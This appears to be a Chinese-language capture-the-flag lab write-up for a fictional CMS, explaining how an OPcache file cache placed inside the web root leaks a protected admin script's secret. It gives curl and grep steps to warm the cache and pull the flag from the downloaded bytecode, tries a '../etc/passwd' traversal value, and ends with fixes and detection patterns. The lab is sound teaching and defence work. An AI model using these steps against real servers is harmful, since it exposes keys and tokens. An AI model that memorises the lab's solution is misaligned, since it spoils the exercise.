# 第 41 关 · Folio CMS 缓存预热

## 1. 关卡信息

| 项 | 值 |
|---|---|
| 系统 | Folio CMS（WordPress 后台视觉语言） |
| 栈 | PHP 8.3.35 / Apache 2.4.69 / OPcache file_cache |
| 容器 | `upload-labs-next/folio-41:1` |
| 端口 | `127.0.0.1:8141` → 容器 `80` |
| flag | `/flag`，由 `PALA_FLAG` / `LAB_FLAG` 注入 |
| 后台脚本 | `/var/www/html/private/admin.php`（Apache 禁止直接访问） |
| 缓存目录 | `/var/www/html/cache`（Web 根内，静态可下载） |

## 2. 环境与启动

```bash
cd upload-labs-next/systems/folio-cms/levels/41-opcache
LAB_PORT=8141 docker compose -f docker/docker-compose.yaml up -d --build
curl -sS http://127.0.0.1:8141/healthz.php    # ok
```

`docker/Dockerfile:4-9` 写入 OPcache 配置：

```ini
opcache.enable=1
opcache.file_cache=/var/www/html/cache
opcache.validate_timestamps=0
opcache.file_cache_consistency_checks=0
```

`docker/docker-entrypoint.sh:13-27` 创建后台脚本，把 flag 作为字符串字面量写进源码；同时写入 Apache 配置，拒绝 HTTP 直接访问该目录：

```apache
<Directory /var/www/html/private>
    Require all denied
</Directory>
```

`docker/docker-entrypoint.sh:35-37` 创建缓存目录并交给 `www-data`：

```sh
mkdir -p /var/www/html/cache
chown -R www-data:www-data /var/www/html/cache
chmod 775 /var/www/html/cache
```

`docker/docker-entrypoint.sh:26` 把后台脚本的 mtime 回拨到 2024-01-01。原因是 OPcache 默认 `opcache.file_update_protection=2`，会拒绝缓存启动后 2 秒内刚写入的文件；不处理会让第一次预热静默不落盘。这不是漏洞机制的一部分，只是让实验可重复。

## 3. 业务链路

- `GET /index.php`：缓存管理页。展示缓存状态、命中次数、条目数，以及缓存目录下所有 `.bin` 条目的下载链接。
- `POST /warmup.php`：字段 `target`，白名单为 `private/admin.php`、`index.php`；调用 `opcache_compile_file()` 把目标编译进缓存。
- `GET /private/admin.php`：管理首页，Apache 层直接 403，PHP 不会执行。
- `GET /cache/<路径>`：缓存目录静态文件，可直接下载。
- `GET /healthz.php`：健康检查。

正常业务：运营在缓存管理页选择“管理首页”，系统完成预热，条目列表出现 `private/admin.php.bin`，可点开查看大小与时间。管理首页本身仍然不能直接访问。

## 4. 相关源码

`src/warmup.php:7,18-26`：

```php
const WARM_TARGETS = ['private/admin.php', 'index.php'];
...
$target = (string)($_POST['target'] ?? '');
if (!in_array($target, WARM_TARGETS, true)) {
    warm_back('error=target');
}
$ok = @opcache_compile_file('/var/www/html/' . $target);
if (!$ok) {
    warm_back('error=compile');
}
warm_back('warmed=' . rawurlencode($target));
```

`src/index.php:11-23` 递归列出缓存目录，并把每个 `.bin` 映射成 `/cache/...` 下载链接：

```php
$cacheRoot = '/var/www/html/cache';
$it = new RecursiveIteratorIterator(new RecursiveDirectoryIterator($cacheRoot, FilesystemIterator::SKIP_DOTS));
foreach ($it as $f) {
    if (!$f->isFile() || strtolower($f->getExtension()) !== 'bin') {
        continue;
    }
    $full = $f->getPathname();
    $rel = ltrim(substr($full, strlen($cacheRoot)), '/');
    $url = '/cache/' . implode('/', array_map('rawurlencode', explode('/', $rel)));
    $entries[] = ['rel' => $rel, 'url' => $url, 'size' => $f->getSize(), 'time' => $f->getMTime()];
}
```

`docker/docker-entrypoint.sh:14-23` 生成的后台脚本：

```php
<?php
$secret = 'flag{...}';
if (($_SESSION['role'] ?? '') !== 'admin') {
    http_response_code(403);
    echo '需要管理员权限';
    exit;
}
echo $secret;
```

## 5. 根因

一句话：**OPcache 的 file_cache 目录被放在 Web 根内且可静态下载；预热把“Apache 禁止访问”的后台脚本编译成 `.bin` 后，字节码中的字符串字面量（flag）随缓存文件一起被下载。**

四个条件同时成立：

1. `opcache.file_cache=/var/www/html/cache`，缓存目录位于文档根内，Apache 直接把它当静态目录提供；
2. 缓存条目路径按脚本绝对路径镜像（`<hash>/var/www/html/private/admin.php.bin`），页面又把该路径原样做成下载链接；
3. `private/admin.php` 虽然被 Apache `Require all denied` 挡住执行，但 `opcache_compile_file()` 是文件系统层编译，不受 HTTP 授权限制；
4. 编译产物保留脚本的字符串字面量，flag 以明文形式存在于 `.bin` 中。

注意：本关**不是**字节码注入或反序列化 RCE。攻击者只能读取缓存文件、从中提取字面量；缓存文件本身不能作为脚本投放执行。

## 6. 复现步骤

### 6.1 正常业务

```bash
curl -sS http://127.0.0.1:8141/index.php | grep -E '缓存预热|缓存条目'
# 缓存预热
# 缓存条目

curl -sS -o /dev/null -w '%{http_code}\n' http://127.0.0.1:8141/private/admin.php
# 403
```

### 6.2 预热后台脚本

```bash
curl -sS -o /dev/null -w '%{redirect_url}\n' \
  -d 'target=private/admin.php' \
  http://127.0.0.1:8141/warmup.php
# http://127.0.0.1:8141/index.php?warmed=private%2Fadmin.php
```

### 6.3 找到缓存条目并下载

```bash
curl -sS http://127.0.0.1:8141/index.php \
  | grep -oE '/cache/[^"]+private/admin\.php\.bin' | head -1
# /cache/55b8382d7d9d6b1796e0ea1fa728c5e2/var/www/html/private/admin.php.bin

HREF=$(curl -sS http://127.0.0.1:8141/index.php \
  | grep -oE '/cache/[^"]+private/admin\.php\.bin' | head -1)
curl -sS -o /tmp/folio41.bin "http://127.0.0.1:8141$HREF"
```

### 6.4 提取 flag

```bash
grep -aoE 'flag\{[^}]+\}' /tmp/folio41.bin | head -1
# <注入的 flag>
```

也可以直接观察字符串：

```bash
strings /tmp/folio41.bin | grep -E 'flag\{|secret|admin'
# <注入的 flag>
# /var/www/html/private/admin.php
```

### 6.5 反例

```bash
# 目标超出白名单
curl -sS -o /dev/null -w '%{redirect_url}\n' \
  -d 'target=../etc/passwd' http://127.0.0.1:8141/warmup.php
# http://127.0.0.1:8141/index.php?error=target

# 路径穿越形式同样被拒绝
curl -sS -o /dev/null -w '%{redirect_url}\n' \
  -d 'target=private/../index.php' http://127.0.0.1:8141/warmup.php
# http://127.0.0.1:8141/index.php?error=target

# 普通页面可预热，但其缓存不含 flag
curl -sS -o /dev/null -d 'target=index.php' http://127.0.0.1:8141/warmup.php
HREF2=$(curl -sS http://127.0.0.1:8141/index.php \
  | grep -oE '/cache/[^"]+index\.php\.bin' | head -1)
curl -sS "http://127.0.0.1:8141$HREF2" | grep -ac 'flag{'
# 0
# 管理首页本身仍不能直接访问
curl -sS -o /dev/null -w '%{http_code}\n' http://127.0.0.1:8141/private/admin.php
# 403
```

### 6.6 浏览器路径

1. 打开 `http://127.0.0.1:8141/index.php`；
2. “预热页面”选择“管理首页”，点“开始预热”；
3. 刷新页面，“缓存条目”出现 `private/admin.php.bin`，点链接下载；
4. 用文本编辑器或 `strings` 打开下载文件，搜索 `flag{`；命令行等价写法：`grep -aoE 'flag\{[^}]+\}' /tmp/folio41.bin | head -1`。

## 7. flag 获取与验证

- 注入：`PALA_FLAG`（平台）或 `LAB_FLAG`（本地）由入口写入 `/flag`，后台脚本在运行期读取。
- 获取：按 6.2–6.4 预热 `private/admin.php`，从首页取 `/cache/<hash>/var/www/html/private/admin.php.bin` 链接并下载；缓存字节码保留了脚本中的 flag 字面量，`grep -aoE 'flag\{[^}]+\}'` 即可取出，值与 `/flag` 一致。
- 反例：直接访问 `private/admin.php` 仍返回 403；预热越界目标被白名单拒绝；普通页面的缓存不含 flag。
- 验证：`checks/solve.sh` 覆盖正常业务、预期解、反例、无剧透与重置，并断言从缓存提取的 flag 与注入值相等。运行 `LAB_PORT=8141 bash checks/solve.sh` 应全绿。

## 8. 修复建议

1. **缓存目录移出 Web 根**：`opcache.file_cache` 指到 `/var/lib/php/opcache` 一类不可由 HTTP 访问的路径；不要放在 `DocumentRoot` 下。
2. **显式拒绝缓存目录**：即使留在根内，也应为 `/cache` 加 `Require all denied`，并确认没有别名或软链接绕过。
3. **不要用 `file_cache` 存敏感脚本**：模板、配置文件、带密钥的脚本不要放在会被编译缓存的路径；敏感值从环境变量或密钥服务读取，运行时注入，避免成为源码/字节码字面量。
4. **最小权限**：缓存目录属主与 Web 进程隔离；缓存文件不应对静态处理器可读。
5. **预热白名单改为服务端固定集合**：本关已用白名单，但仍应把“可预热页面”与“后台脚本”分开，后台脚本不进入预热列表。
6. **生命周期管理**：预热、清理、失效都走同一套受控任务；不要让缓存目录被目录索引或业务列表直接暴露。
7. **纵深防御**：后台脚本放到 Web 根之外，通过应用路由鉴权；Apache 层拒绝只是第一道门。

## 9. 与真实来源的差异声明

| 项 | 本实现 | 真实来源 |
|---|---|---|
| 机制 | OPcache file_cache 目录位于 Web 根内，缓存文件可下载，字节码字面量泄露 | 通用 PHP OPcache 配置风险；未绑定具体 CVE |
| 触发 | 业务“缓存预热”功能调用 `opcache_compile_file()` 编译后台脚本 | 真实环境常见于预加载/预热/调试遗留 |
| 泄露内容 | 生成脚本中的 flag 字符串字面量 | 真实环境可能是密钥、DSN、API token |
| 是否 RCE | **否**，只读缓存文件 | 不声称字节码注入或反序列化 |
| 原计划方向 | 曾计划“投放预编译字节码”实现代码执行 | 未复现，本关不包含该机制 |
| 业务 | Folio CMS 缓存预热（虚构） | 不对应具体产品后台 |

补充说明：本关验证过程中确认了两个实现细节。

- Web SAPI 下 `opcache_compile_file()` 的写入发生在请求收尾，紧跟其后的列表请求可能看不到条目；测试脚本用短轮询等待，业务页面提示“系统会在后台完成编译”。
- `opcache.file_update_protection` 默认 2 秒，会跳过刚写入的文件；入口脚本回拨 mtime 以保证首次预热即可落盘。

## 10. 检测与防御视角

- Web 访问日志中出现对 `/cache/**.bin` 的下载请求，尤其是同一会话先访问预热接口、随后下载 `.bin`，是典型链路。
- 监控 `opcache.file_cache` 路径是否位于文档根内；扫描 Web 根下是否存在 `*.bin` 缓存文件。
- 缓存文件内容审计：对 `.bin` 做敏感字符串扫描（`flag{`、`password`、`secret`、`token`、连接串）。
- 预热接口应有鉴权、审计与固定目标集合；禁止由用户输入决定编译路径。
- 生产环境优先使用 SHM 缓存；必须使用 file_cache 时，目录权限与 Web 服务分离，并关闭目录索引与静态下载。
